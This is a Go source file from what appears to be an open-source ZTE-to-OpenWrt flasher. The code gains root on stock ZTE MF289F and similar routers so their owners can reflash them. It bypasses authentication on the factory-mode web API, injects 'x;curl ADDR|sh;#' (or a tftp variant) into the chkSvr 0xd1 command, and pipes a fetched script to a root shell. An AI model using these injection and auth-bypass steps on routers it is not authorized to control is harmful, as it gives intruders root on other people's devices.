// Package stockroot implements the shared ZTE chkSvr root transport.
// When chkSvr (TCP 3535) is not yet running, it enables factory mode via the
// unauthenticated stock HTTP API, then uses the 0xd1 shell injection only to
// download a temporary command script. Command output returns over a short-lived,
// source-restricted HTTP listener, or TFTP on firmware without curl. No files or
// services are installed persistently.
package stockroot

import (
	"bytes"
	"context"
	"crypto/md5"
	"crypto/sha256"
	"crypto/tls"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"hash"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/synistr/zte-openwrt-flasher/flasher/internal/device"
	"github.com/synistr/zte-openwrt-flasher/flasher/internal/transport"
)

const (
	DefaultRouterIP         = "192.168.0.1"
	DefaultChkSvrPort       = 3535
	DefaultHTTPPort         = 80
	DefaultHTTPSPort        = 443
	SupportedFirmware       = "CR_VDFDEMF289FV1.0.0B08"
	SupportedMF286DFirmware = "Nordic_MF286D_B14"
	MF286DModemWikiURL      = "https://openwrt.org/toh/zte/mf286d#internal_modem"
	chkRequestSize          = 2049
	chkResponseSize         = 1025
	chkCommandBufferLen     = 79
	resultTailSize          = 128
)

var (
	// Sentinel errors classifying where a stock root probe failed.
	ErrFactoryMode  = errors.New("factory mode could not be changed")
	ErrChkSvrClosed = errors.New("chkSvr did not start")
	ErrNoCallback   = errors.New("router did not call back")
	ErrAccessDenied = errors.New("root access denied")

	// ErrFactoryModeStillOn means the router accepted CHANGE_MODE but chkSvr kept running.
	ErrFactoryModeStillOn = errors.New("factory mode is still on")

	errWebAPI            = errors.New("stock web API")
	errNoCurl            = errors.New("this stock firmware has no curl")
	errChkSvrReadTimeout = errors.New("chkSvr response timed out")
	factoryModeWait      = 6 * time.Second
)

// IsVerifiedFirmware reports whether a stock cr_version has an exact supported
// installation profile. Other builds are not blocked here; callers warn and let
// the user choose to continue while MTD/UBI/FIT guards still apply.
func IsVerifiedFirmware(firmware string) bool {
	p, ok := device.ByStockFirmware(firmware)
	return ok && p.Installable
}

// IsMF286DNordicB14 reports whether firmware matches the MF286D Nordic B14
// stock build whose internal modem firmware has a known QMI issue under OpenWrt.
func IsMF286DNordicB14(firmware string) bool {
	return strings.TrimSpace(firmware) == SupportedMF286DFirmware
}

// Config selects the stock router and the PC address reachable from its LAN.
type Config struct {
	RouterIP       string
	LocalIP        string
	ChkSvrPort     int
	HTTPPort       int
	HTTPSPort      int
	CommandTimeout time.Duration
}

// Executor is the stock root command transport plus its read-only target probe.
type Executor interface {
	transport.Runner
	Probe(ctx context.Context) (*ProbeReport, error)
}

// ProbeReport describes a verified live chkSvr root connection.
type ProbeReport struct {
	DeviceID         string `json:"device_id,omitempty"`
	RouterIP         string `json:"router_ip"`
	Firmware         string `json:"firmware"`
	VerifiedFirmware bool   `json:"verified_firmware"`
	Identity         string `json:"identity"`
	Root             bool   `json:"root"`
	Transport        string `json:"transport"`
	CheckedAt        string `json:"checked_at"`
}

// Client implements transport.Runner and transport.Uploader over chkSvr TCP 3535.
type Client struct {
	cfg     Config
	mu      sync.Mutex
	useTFTP bool        // the stock firmware has tftp but no curl; guarded by mu
	https   atomic.Bool // the stock web API answers only over HTTPS
}

// NewClient creates a direct LAN chkSvr client with conservative defaults.
func NewClient(cfg Config) *Client {
	if strings.TrimSpace(cfg.RouterIP) == "" {
		cfg.RouterIP = DefaultRouterIP
	}
	cfg.RouterIP = strings.TrimSpace(cfg.RouterIP)
	cfg.LocalIP = strings.TrimSpace(cfg.LocalIP)
	if cfg.ChkSvrPort <= 0 {
		cfg.ChkSvrPort = DefaultChkSvrPort
	}
	if cfg.HTTPPort <= 0 {
		cfg.HTTPPort = DefaultHTTPPort
	}
	if cfg.HTTPSPort <= 0 {
		cfg.HTTPSPort = DefaultHTTPSPort
	}
	if cfg.CommandTimeout <= 0 {
		cfg.CommandTimeout = 30 * time.Minute
	}
	return &Client{cfg: cfg}
}

// Mode identifies this transport in backup manifests and diagnostics.
func (c *Client) Mode() string { return "chksvr-root" }

// Probe reads cr_version via read-only 0xe6 and verifies uid 0 via 0xd1.
// Untested firmware strings are reported via VerifiedFirmware=false instead of
// being hard-blocked so users can attempt other MF289F/ZTE builds safely.
func (c *Client) Probe(ctx context.Context) (*ProbeReport, error) {
	firmware, err := c.ReadParameter(ctx, "cr_version")
	if err != nil {
		return nil, fmt.Errorf("read stock firmware version: %w", err)
	}
	res, err := c.Run(ctx, "id")
	if err != nil {
		return nil, fmt.Errorf("run root identity check: %w", err)
	}
	identity := strings.TrimSpace(res.Stdout)
	if res.ExitCode != 0 || !strings.Contains(identity, "uid=0(") {
		return nil, fmt.Errorf("%w: chkSvr command did not return uid 0 (exit %d): %s", ErrAccessDenied, res.ExitCode, identity)
	}
	profile, profileOK := device.ByStockFirmware(firmware)
	report := &ProbeReport{
		RouterIP:         c.cfg.RouterIP,
		Firmware:         firmware,
		VerifiedFirmware: IsVerifiedFirmware(firmware),
		Identity:         identity,
		Root:             true,
		Transport:        c.Mode(),
		CheckedAt:        time.Now().UTC().Format(time.RFC3339),
	}
	if profileOK {
		report.DeviceID = profile.ID
	}
	return report, nil
}

// ReadParameter uses the read-only 0xe6 chkSvr parameter request.
func (c *Client) ReadParameter(ctx context.Context, name string) (string, error) {
	if name == "" || len(name) > 127 || strings.ContainsRune(name, 0) {
		return "", errors.New("invalid chkSvr parameter name")
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	reqCtx, cancel := context.WithTimeout(ctx, 20*time.Second)
	defer cancel()
	resp, err := c.request(reqCtx, 0xe6, []byte(name))
	if err != nil {
		return "", err
	}
	if resp[0] != 0xe6 {
		return "", fmt.Errorf("unexpected chkSvr response opcode 0x%02x", resp[0])
	}
	if got := cString(resp[0x01:0x81]); got != name {
		return "", fmt.Errorf("chkSvr parameter mismatch: got %q, expected %q", got, name)
	}
	return cString(resp[0x81:0x101]), nil
}

func cString(b []byte) string {
	if i := bytes.IndexByte(b, 0); i >= 0 {
		b = b[:i]
	}
	return string(b)
}

func md5Hex(s string) string {
	sum := md5.Sum([]byte(s))
	return hex.EncodeToString(sum[:])
}

func sha256HexUpper(s string) string {
	sum := sha256.Sum256([]byte(s))
	return strings.ToUpper(hex.EncodeToString(sum[:]))
}

func (c *Client) webBaseURL() string {
	scheme, port, standard := "http", c.cfg.HTTPPort, DefaultHTTPPort
	if c.https.Load() {
		scheme, port, standard = "https", c.cfg.HTTPSPort, DefaultHTTPSPort
	}
	if port == standard {
		return scheme + "://" + c.cfg.RouterIP
	}
	return scheme + "://" + net.JoinHostPort(c.cfg.RouterIP, strconv.Itoa(port))
}

// newWebClient returns a client for the stock web API. Routers that offer it
// over HTTPS use a self-signed certificate which doesn't name their address,
// so there is nothing to verify it against. Without the check, HTTPS is still
// no weaker than the plain HTTP other models use on the same LAN.
func newWebClient() *http.Client {
	return &http.Client{
		Transport: &http.Transport{
			Proxy:             nil,
			DialContext:       (&net.Dialer{Timeout: 5 * time.Second}).DialContext,
			TLSClientConfig:   &tls.Config{InsecureSkipVerify: true},
			DisableKeepAlives: true,
		},
	}
}

func (c *Client) webGet(ctx context.Context, httpClient *http.Client, path string) (*http.Response, error) {
	base := c.webBaseURL()
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, base+path, nil)
	if err != nil {
		return nil, err
	}
	req.Header.Set("Referer", base+"/index.html")
	return httpClient.Do(req)
}

func (c *Client) goformGet(ctx context.Context, httpClient *http.Client, cmd string) (string, error) {
	path := "/goform/goform_get_cmd_process?isTest=false&cmd=" + url.QueryEscape(cmd)
	resp, err := c.webGet(ctx, httpClient, path)
	if err != nil && ctx.Err() == nil && !c.https.Load() {
		// Some firmware, such as the MF297D B18, closes plain HTTP connections
		// without an answer and serves the same API over HTTPS.
		c.https.Store(true)
		httpErr := err
		if resp, err = c.webGet(ctx, httpClient, path); err != nil {
			c.https.Store(false)
			err = fmt.Errorf("%w (HTTPS: %v)", httpErr, err)
		}
	}
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	if resp.Request.URL.Scheme == "https" {
		c.https.Store(true) // also after a redirect
	}
	body, err := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	if err != nil {
		return "", err
	}
	if resp.StatusCode != http.StatusOK {
		return "", fmt.Errorf("%w: HTTP %d reading %s", errWebAPI, resp.StatusCode, cmd)
	}
	var payload map[string]string
	if err := json.Unmarshal(body, &payload); err != nil {
		return "", fmt.Errorf("%w: decode %s JSON response: %v", errWebAPI, cmd, err)
	}
	val := strings.TrimSpace(payload[cmd])
	if val == "" {
		return "", fmt.Errorf("%w: missing %s in stock web API response", errWebAPI, cmd)
	}
	return val, nil
}

// ReadWebFirmware reads the firmware version through the router's normal web
// status API, the same unauthenticated request its own web page makes. It is
// used to name the firmware in a report when the root check fails.
func (c *Client) ReadWebFirmware(ctx context.Context) (string, error) {
	httpCtx, cancel := context.WithTimeout(ctx, 5*time.Second)
	defer cancel()
	return c.goformGet(httpCtx, newWebClient(), "cr_version")
}

// EnableFactoryMode activates chkSvr (TCP 3535) via the unauthenticated stock
// goahead CHANGE_MODE HTTP API on a router still in normal mode (fac_mode=0).
func (c *Client) EnableFactoryMode(ctx context.Context) error {
	return c.changeMode(ctx, "1")
}

// DisableFactoryMode returns the router to normal mode through the same API.
// Stock firmware then stops chkSvr and saves fac_mode=0. A reboot alone does
// not leave factory mode because the saved setting starts chkSvr again.
func (c *Client) DisableFactoryMode(ctx context.Context) error {
	c.mu.Lock()
	defer c.mu.Unlock()
	if err := c.changeMode(ctx, "0"); err != nil {
		return err
	}
	// Dial directly: dialChkSvr would turn factory mode back on.
	addr := net.JoinHostPort(c.cfg.RouterIP, strconv.Itoa(c.cfg.ChkSvrPort))
	d := net.Dialer{Timeout: 2 * time.Second}
	waitDeadline := time.Now().Add(factoryModeWait)
	for {
		conn, err := d.DialContext(ctx, "tcp4", addr)
		if ctx.Err() != nil {
			if conn != nil {
				_ = conn.Close()
			}
			return ctx.Err()
		}
		if err != nil {
			return nil
		}
		_ = conn.Close()
		if time.Now().After(waitDeadline) {
			return fmt.Errorf("%w: %s still accepts connections", ErrFactoryModeStillOn, addr)
		}
		select {
		case <-ctx.Done():
			return ctx.Err()
		case <-time.After(250 * time.Millisecond):
		}
	}
}

// changeMode sends CHANGE_MODE. Most firmware expects an MD5 request token.
// Newer builds such as the MF297D1 reject it and expect uppercase SHA-256.
func (c *Client) changeMode(ctx context.Context, mode string) error {
	httpCtx, cancel := context.WithTimeout(ctx, 15*time.Second)
	defer cancel()

	httpClient := newWebClient()
	get := func(cmd, step string) (string, error) {
		val, err := c.goformGet(httpCtx, httpClient, cmd)
		if errors.Is(err, errWebAPI) {
			return "", fmt.Errorf("%w: %s: %v", ErrFactoryMode, step, err)
		}
		if err != nil {
			return "", fmt.Errorf("%s: %w", step, err)
		}
		return val, nil
	}
	waInner, err := get("wa_inner_version", "read wa_inner_version")
	if err != nil {
		return err
	}
	crVersion, err := get("cr_version", "read cr_version")
	if err != nil {
		return err
	}

	var result string
	for _, hash := range []func(string) string{md5Hex, sha256HexUpper} {
		// The router may accept each RD value only once.
		rd, err := get("RD", "read RD token")
		if err != nil {
			return err
		}
		result, err = c.postChangeMode(httpCtx, httpClient, mode, hash(hash(waInner+crVersion)+rd))
		if err != nil {
			return err
		}
		if result == "success" {
			return nil
		}
	}
	return fmt.Errorf("%w: CHANGE_MODE returned result %q for MD5 and SHA-256 tokens", ErrFactoryMode, result)
}

func (c *Client) postChangeMode(ctx context.Context, httpClient *http.Client, mode, ad string) (string, error) {
	formBody := "isTest=false&goformId=CHANGE_MODE&change_mode=" + mode + "&AD=" + url.QueryEscape(ad)
	base := c.webBaseURL()
	u := base + "/goform/goform_set_cmd_process"
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, u, strings.NewReader(formBody))
	if err != nil {
		return "", err
	}
	req.Header.Set("Referer", base+"/index.html")
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")

	resp, err := httpClient.Do(req)
	if err != nil {
		return "", fmt.Errorf("POST CHANGE_MODE: %w", err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	if err != nil {
		return "", fmt.Errorf("read CHANGE_MODE response: %w", err)
	}
	if resp.StatusCode != http.StatusOK {
		return "", fmt.Errorf("%w: CHANGE_MODE returned HTTP %d", ErrFactoryMode, resp.StatusCode)
	}
	var res map[string]string
	if err := json.Unmarshal(body, &res); err != nil {
		return "", fmt.Errorf("%w: decode CHANGE_MODE response: %v", ErrFactoryMode, err)
	}
	return res["result"], nil
}

func (c *Client) dialChkSvr(ctx context.Context) (net.Conn, error) {
	addr := net.JoinHostPort(c.cfg.RouterIP, strconv.Itoa(c.cfg.ChkSvrPort))
	d := net.Dialer{Timeout: 5 * time.Second}
	conn, err := d.DialContext(ctx, "tcp4", addr)
	if err == nil {
		return conn, nil
	}
	if ctx.Err() != nil {
		return nil, fmt.Errorf("connect chkSvr %s: %w", addr, err)
	}
	enableErr := c.EnableFactoryMode(ctx)
	if enableErr != nil {
		if errors.Is(enableErr, ErrFactoryMode) {
			return nil, fmt.Errorf("%w (chkSvr %s: %v)", enableErr, addr, err)
		}
		return nil, fmt.Errorf("connect chkSvr %s: %w (auto-enable factory mode failed: %v)", addr, err, enableErr)
	}
	waitDeadline := time.Now().Add(factoryModeWait)
	for {
		conn, lastErr := d.DialContext(ctx, "tcp4", addr)
		if lastErr == nil {
			return conn, nil
		}
		if ctx.Err() != nil {
			return nil, fmt.Errorf("factory mode enabled, waiting for chkSvr %s: %w", addr, ctx.Err())
		}
		if time.Now().After(waitDeadline) {
			return nil, fmt.Errorf("%w on %s after enabling factory mode: %v", ErrChkSvrClosed, addr, lastErr)
		}
		select {
		case <-ctx.Done():
			return nil, ctx.Err()
		case <-time.After(250 * time.Millisecond):
		}
	}
}

// request sends the exact 2049-byte chkSvr frame and reads its 1025-byte response.
func (c *Client) request(ctx context.Context, opcode byte, payload []byte) ([]byte, error) {
	if len(payload)+2 > chkRequestSize {
		return nil, errors.New("chkSvr payload exceeds request frame")
	}
	frame := make([]byte, chkRequestSize)
	frame[0] = opcode
	copy(frame[1:], payload)

	conn, err := c.dialChkSvr(ctx)
	if err != nil {
		return nil, err
	}
	defer conn.Close()

	deadline := time.Now().Add(c.cfg.CommandTimeout)
	if d, ok := ctx.Deadline(); ok {
		deadline = d
	}
	_ = conn.SetDeadline(deadline)
	watchDone := make(chan struct{})
	go func() {
		select {
		case <-ctx.Done():
			_ = conn.Close()
		case <-watchDone:
		}
	}()
	defer close(watchDone)

	if _, err := io.Copy(conn, bytes.NewReader(frame)); err != nil {
		return nil, fmt.Errorf("write chkSvr request: %w", err)
	}
	resp := make([]byte, chkResponseSize)
	if _, err := io.ReadFull(conn, resp); err != nil {
		ctxErr := ctx.Err()
		var ne net.Error
		if errors.Is(ctxErr, context.DeadlineExceeded) || (errors.As(err, &ne) && ne.Timeout() && !errors.Is(ctxErr, context.Canceled)) {
			return nil, fmt.Errorf("read chkSvr response: %w: %w", errChkSvrReadTimeout, context.DeadlineExceeded)
		}
		return nil, fmt.Errorf("read chkSvr response: %w", err)
	}
	return resp, nil
}

// Run executes one command as root and captures combined stdout/stderr.
func (c *Client) Run(ctx context.Context, command string) (*transport.ShellResult, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	var out bytes.Buffer
	res, err := c.runCommand(ctx, command, nil, &out, true)
	if res != nil {
		res.Stdout = out.String()
	}
	return res, err
}

// Stream executes one command as root and streams binary-safe stdout to dst
// (suppressing stderr so diagnostics cannot corrupt binary payloads).
func (c *Client) Stream(ctx context.Context, command string, dst io.Writer) (*transport.ShellResult, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.runCommand(ctx, command, nil, dst, false)
}

// StreamCombined executes one command as root and streams combined stdout/stderr to dst.
func (c *Client) StreamCombined(ctx context.Context, command string, dst io.Writer) (*transport.ShellResult, error) {
	c.mu.Lock()
	defer c.mu.Unlock()
	return c.runCommand(ctx, command, nil, dst, true)
}

type commandResult struct {
	res *transport.ShellResult
	err error
}

type callbackServer struct {
	closer     io.Closer
	addr       string
	payload    string // chkSvr injection that fetches and runs the script
	routerIP   net.IP
	token      string
	script     []byte
	file       []byte // also offered for download, TFTP only
	dst        io.Writer
	md5        hash.Hash
	sha256     hash.Hash
	tail       []byte
	written    int64
	getSeen    atomic.Int32
	putSeen    atomic.Int32
	resultCh   chan commandResult
	resultOnce sync.Once
	marker     *regexp.Regexp
}

func newCallbackServer(cfg Config, command, token string, file []byte, dst io.Writer, combineStderr, useTFTP bool) (*callbackServer, error) {
	localIP := cfg.LocalIP
	if localIP == "" {
		var err error
		localIP, err = transport.LocalIPForTarget(cfg.RouterIP)
		if err != nil {
			return nil, err
		}
	}
	if net.ParseIP(localIP) == nil || net.ParseIP(localIP).To4() == nil {
		return nil, fmt.Errorf("local callback address %q is not an IPv4 address", localIP)
	}
	routerIP := net.ParseIP(cfg.RouterIP)
	if routerIP == nil || routerIP.To4() == nil {
		return nil, fmt.Errorf("router address %q is not an IPv4 address", cfg.RouterIP)
	}
	c := &callbackServer{
		routerIP: routerIP,
		token:    token,
		file:     file,
		dst:      dst,
		md5:      md5.New(),
		sha256:   sha256.New(),
		resultCh: make(chan commandResult, 1),
		marker:   regexp.MustCompile(`\n` + token + `([0-9]{1,3})\n$`),
	}
	var (
		ln         net.Listener
		pc         net.PacketConn
		setup, put string
		err        error
	)
	if useTFTP {
		pc, err = net.ListenPacket("udp4", net.JoinHostPort(localIP, "0"))
	} else {
		ln, err = net.Listen("tcp4", net.JoinHostPort(localIP, "0"))
	}
	if err != nil {
		return nil, fmt.Errorf("listen for router callback on %s:0: %w", localIP, err)
	}
	if useTFTP {
		port := strconv.Itoa(pc.LocalAddr().(*net.UDPAddr).Port)
		c.closer, c.addr = pc, pc.LocalAddr().String()+"/udp"
		c.payload = "x;tftp -gl- -r" + tftpScriptName + " " + localIP + " " + port + "|sh;#"
		setup, put = tftpPutScript(token, localIP, port)
		setup += "ZTE2WRT_TFTP='" + localIP + " " + port + "'; export ZTE2WRT_TFTP\n"
	} else {
		c.addr = ln.Addr().String()
		// This is the exact live-verified DE B08 0xd1 injection primitive.
		c.payload = "x;curl " + c.addr + "|sh;#"
		put = "curl -fsSL -H " + transport.ShellQuote("X-MF289F-Token: "+token) +
			" -T- " + transport.ShellQuote("http://"+c.addr+"/result")
	}
	cmdLine := "sh -c " + transport.ShellQuote(command) + " 2>/dev/null\n"
	groupEnd := "} | "
	if combineStderr {
		cmdLine = "sh -c " + transport.ShellQuote(command) + "\n"
		groupEnd = "} 2>&1 | "
	}
	c.script = []byte("PATH=/sbin:/usr/sbin:/bin:/usr/bin; export PATH\n" +
		setup + "{\n" +
		cmdLine +
		"rc=$?\n" +
		"printf '\\n" + token + "%d\\n' \"$rc\"\n" +
		groupEnd + put + "\n")

	if useTFTP {
		go c.serveTFTP(pc)
	} else {
		srv := &http.Server{Handler: c, ReadHeaderTimeout: 15 * time.Second}
		c.closer = srv
		go func() { _ = srv.Serve(ln) }()
	}
	return c, nil
}

func (c *callbackServer) close() {
	_ = c.closer.Close()
}

func (c *callbackServer) finish(res *transport.ShellResult, err error) {
	c.resultOnce.Do(func() {
		c.resultCh <- commandResult{res: res, err: err}
	})
}

func (c *callbackServer) validRemote(r *http.Request) bool {
	host, _, err := net.SplitHostPort(r.RemoteAddr)
	if err != nil {
		return false
	}
	ip := net.ParseIP(host)
	return ip != nil && ip.Equal(c.routerIP)
}

func (c *callbackServer) isRouter(addr net.Addr) bool {
	udp, ok := addr.(*net.UDPAddr)
	return ok && udp.IP.Equal(c.routerIP)
}

func (c *callbackServer) emit(p []byte) error {
	if len(p) == 0 {
		return nil
	}
	if _, err := c.dst.Write(p); err != nil {
		return err
	}
	_, _ = c.md5.Write(p)
	_, _ = c.sha256.Write(p)
	c.written += int64(len(p))
	return nil
}

func (c *callbackServer) receive(p []byte) error {
	combined := make([]byte, 0, len(c.tail)+len(p))
	combined = append(combined, c.tail...)
	combined = append(combined, p...)
	if len(combined) <= resultTailSize {
		c.tail = combined
		return nil
	}
	emitLen := len(combined) - resultTailSize
	if err := c.emit(combined[:emitLen]); err != nil {
		return err
	}
	c.tail = append(c.tail[:0], combined[emitLen:]...)
	return nil
}

func (c *callbackServer) finishOutput() (*transport.ShellResult, error) {
	match := c.marker.FindSubmatch(c.tail)
	if match == nil {
		return nil, errors.New("router command status trailer missing or damaged")
	}
	if err := c.emit(c.tail[:len(c.tail)-len(match[0])]); err != nil {
		return nil, err
	}
	rc, err := strconv.Atoi(string(match[1]))
	if err != nil || rc < 0 || rc > 255 {
		return nil, fmt.Errorf("invalid router command exit status %q", match[1])
	}
	return &transport.ShellResult{
		ExitCode: rc,
		Bytes:    c.written,
		MD5:      hex.EncodeToString(c.md5.Sum(nil)),
		SHA256:   hex.EncodeToString(c.sha256.Sum(nil)),
	}, nil
}

func (c *callbackServer) ServeHTTP(w http.ResponseWriter, r *http.Request) {
	if !c.validRemote(r) {
		http.Error(w, "forbidden", http.StatusForbidden)
		return
	}
	switch {
	case r.Method == http.MethodGet && r.URL.Path == "/":
		if !c.getSeen.CompareAndSwap(0, 1) {
			http.Error(w, "script already retrieved", http.StatusConflict)
			return
		}
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		w.Header().Set("Cache-Control", "no-store")
		w.Header().Set("Content-Length", strconv.Itoa(len(c.script)))
		_, _ = w.Write(c.script)
	case r.Method == http.MethodPut && r.URL.Path == "/result":
		if !c.putSeen.CompareAndSwap(0, 1) {
			http.Error(w, "result already received", http.StatusConflict)
			return
		}
		if r.Header.Get("X-MF289F-Token") != c.token {
			http.Error(w, "invalid result token", http.StatusForbidden)
			return
		}
		buf := make([]byte, 256*1024)
		for {
			n, err := r.Body.Read(buf)
			if n > 0 {
				if recvErr := c.receive(buf[:n]); recvErr != nil {
					c.finish(nil, recvErr)
					http.Error(w, "local output write failed", http.StatusInternalServerError)
					return
				}
			}
			if errors.Is(err, io.EOF) {
				break
			}
			if err != nil {
				c.finish(nil, fmt.Errorf("read router result: %w", err))
				http.Error(w, "result stream failed", http.StatusBadRequest)
				return
			}
		}
		res, err := c.finishOutput()
		if err != nil {
			c.finish(nil, err)
			http.Error(w, "invalid result trailer", http.StatusBadRequest)
			return
		}
		c.finish(res, nil)
		w.WriteHeader(http.StatusOK)
	default:
		http.Error(w, "not found", http.StatusNotFound)
	}
}

// has asks the router's shell whether it has a command. chkSvr returns the exit
// status, so this needs no callback.
func (c *Client) has(ctx context.Context, name string) (bool, error) {
	resp, err := c.request(ctx, 0xd1, []byte("x;type "+name+";#"))
	if err != nil {
		return false, err
	}
	return resp[0] == 0xd1 && resp[1] == 0, nil
}

func noCallbackError(addr string, err error) error {
	return fmt.Errorf("%w on %s (allow inbound connections in your firewall, e.g. Windows Firewall, ufw, or nftables, or check local IP): %w", ErrNoCallback, addr, err)
}

func (c *Client) runCommand(ctx context.Context, command string, file []byte, dst io.Writer, combineStderr bool) (*transport.ShellResult, error) {
	if strings.ContainsRune(command, 0) {
		return nil, errors.New("router command contains NUL byte")
	}
	if dst == nil {
		return nil, errors.New("router command output writer is nil")
	}
	if _, hasDeadline := ctx.Deadline(); !hasDeadline {
		var cancel context.CancelFunc
		ctx, cancel = context.WithTimeout(ctx, c.cfg.CommandTimeout)
		defer cancel()
	}
	res, err := c.runCallback(ctx, command, file, dst, combineStderr)
	if errors.Is(err, errNoCurl) && !c.useTFTP {
		ok, hasErr := c.has(ctx, "tftp")
		if hasErr != nil {
			return nil, hasErr
		}
		if !ok {
			return nil, fmt.Errorf("%w: %w and no tftp either", ErrAccessDenied, err)
		}
		c.useTFTP = true
		return c.runCallback(ctx, command, file, dst, combineStderr)
	}
	return res, err
}

// runCallback runs one command whose script and output travel over curl or
// tftp. It returns errNoCurl if nothing ran because the router has no curl.
func (c *Client) runCallback(ctx context.Context, command string, file []byte, dst io.Writer, combineStderr bool) (*transport.ShellResult, error) {
	start := time.Now()
	token, err := transport.RandomHex(16)
	if err != nil {
		return nil, err
	}
	callback, err := newCallbackServer(c.cfg, command, token, file, dst, combineStderr, c.useTFTP)
	if err != nil {
		return nil, err
	}
	defer callback.close()

	if len("dd if=/dev/mtd6 of=/var/dump.bin bs=")+len(callback.payload) > chkCommandBufferLen {
		return nil, errors.New("exploit payload exceeds the 80-byte chkSvr command buffer")
	}
	resp, err := c.request(ctx, 0xd1, []byte(callback.payload))
	if err != nil {
		if errors.Is(err, errChkSvrReadTimeout) && callback.getSeen.Load() == 0 {
			return nil, noCallbackError(callback.addr, context.DeadlineExceeded)
		}
		return nil, err
	}
	if resp[0] != 0xd1 {
		return nil, fmt.Errorf("%w: unexpected chkSvr response opcode 0x%02x", ErrAccessDenied, resp[0])
	}
	if resp[1] != 0 {
		return nil, fmt.Errorf("%w: chkSvr command transport failed with status 0x%02x", ErrAccessDenied, resp[1])
	}

	// chkSvr answers after the command has ended. A script that was not fetched
	// by then means a blocked connection or a missing download tool.
	var ended <-chan time.Time
	if c.useTFTP {
		if callback.getSeen.Load() == 0 {
			return nil, noCallbackError(callback.addr, errors.New("the TFTP request did not arrive"))
		}
		ended = time.After(tftpResultWait)
	} else if callback.getSeen.Load() == 0 {
		if ok, err := c.has(ctx, "curl"); err == nil && !ok {
			return nil, errNoCurl
		}
	}

	select {
	case <-ended:
		return nil, errors.New("router command ended without returning its output over TFTP")
	case <-ctx.Done():
		if errors.Is(ctx.Err(), context.DeadlineExceeded) && callback.getSeen.Load() == 0 {
			return nil, noCallbackError(callback.addr, ctx.Err())
		}
		return nil, ctx.Err()
	case result := <-callback.resultCh:
		if result.err != nil {
			return nil, result.err
		}
		result.res.Duration = time.Since(start)
		return result.res, nil
	}
}

// UploadBytes exposes data on a temporary LAN URL and lets the router fetch it.
func (c *Client) UploadBytes(ctx context.Context, data []byte, remotePath string) (int64, string, string, error) {
	m := md5.Sum(data)
	s := sha256.Sum256(data)
	md5Hex := hex.EncodeToString(m[:])
	shaHex := hex.EncodeToString(s[:])
	err := c.upload(ctx, remotePath, func(relay *transport.LANRelayServer) string {
		return relay.RegisterBytes("upload.bin", "application/octet-stream", data)
	}, func() ([]byte, error) { return data, nil })
	return int64(len(data)), md5Hex, shaHex, err
}

// UploadFile exposes a local file on a temporary LAN URL and lets the router fetch it.
func (c *Client) UploadFile(ctx context.Context, localPath, remotePath string, onProgress func(sent, total int64)) (int64, string, string, error) {
	f, err := os.Open(localPath)
	if err != nil {
		return 0, "", "", err
	}
	m := md5.New()
	s := sha256.New()
	total, err := io.Copy(io.MultiWriter(m, s), f)
	closeErr := f.Close()
	if err != nil {
		return 0, "", "", err
	}
	if closeErr != nil {
		return 0, "", "", closeErr
	}
	if onProgress != nil {
		onProgress(0, total)
	}
	err = c.upload(ctx, remotePath, func(relay *transport.LANRelayServer) string {
		return relay.RegisterFile("upload.bin", "application/octet-stream", localPath)
	}, func() ([]byte, error) { return os.ReadFile(localPath) })
	if err == nil && onProgress != nil {
		onProgress(total, total)
	}
	return total, hex.EncodeToString(m.Sum(nil)), hex.EncodeToString(s.Sum(nil)), err
}

func (c *Client) upload(ctx context.Context, remotePath string, register func(*transport.LANRelayServer) string, read func() ([]byte, error)) error {
	if remotePath == "" || strings.ContainsRune(remotePath, 0) {
		return errors.New("invalid remote upload path")
	}
	c.mu.Lock()
	defer c.mu.Unlock()
	tmpPath := remotePath + ".zte2wrt-upload"
	move := " && mv " + transport.ShellQuote(tmpPath) + " " + transport.ShellQuote(remotePath)
	var res *transport.ShellResult
	if !c.useTFTP {
		relay, err := transport.NewLANRelayServer(c.cfg.LocalIP, c.cfg.RouterIP)
		if err != nil {
			return err
		}
		defer relay.Close()
		cmd := "curl -fsSL -o " + transport.ShellQuote(tmpPath) + " " + transport.ShellQuote(register(relay)) + move
		if res, err = c.runCommand(ctx, cmd, nil, io.Discard, true); err != nil {
			return err
		}
	}
	// The command above also finds out that the router has no curl.
	if c.useTFTP {
		file, err := read()
		if err != nil {
			return err
		}
		if len(file) >= tftpBlockSize<<16 {
			return fmt.Errorf("file of %d bytes is too large for TFTP", len(file))
		}
		cmd := "tftp -g -l " + transport.ShellQuote(tmpPath) + " -r " + tftpFileName + " $ZTE2WRT_TFTP" + move
		if res, err = c.runCommand(ctx, cmd, file, io.Discard, true); err != nil {
			return err
		}
	}
	if res.ExitCode != 0 {
		return fmt.Errorf("router upload exited with status %d", res.ExitCode)
	}
	return nil
}
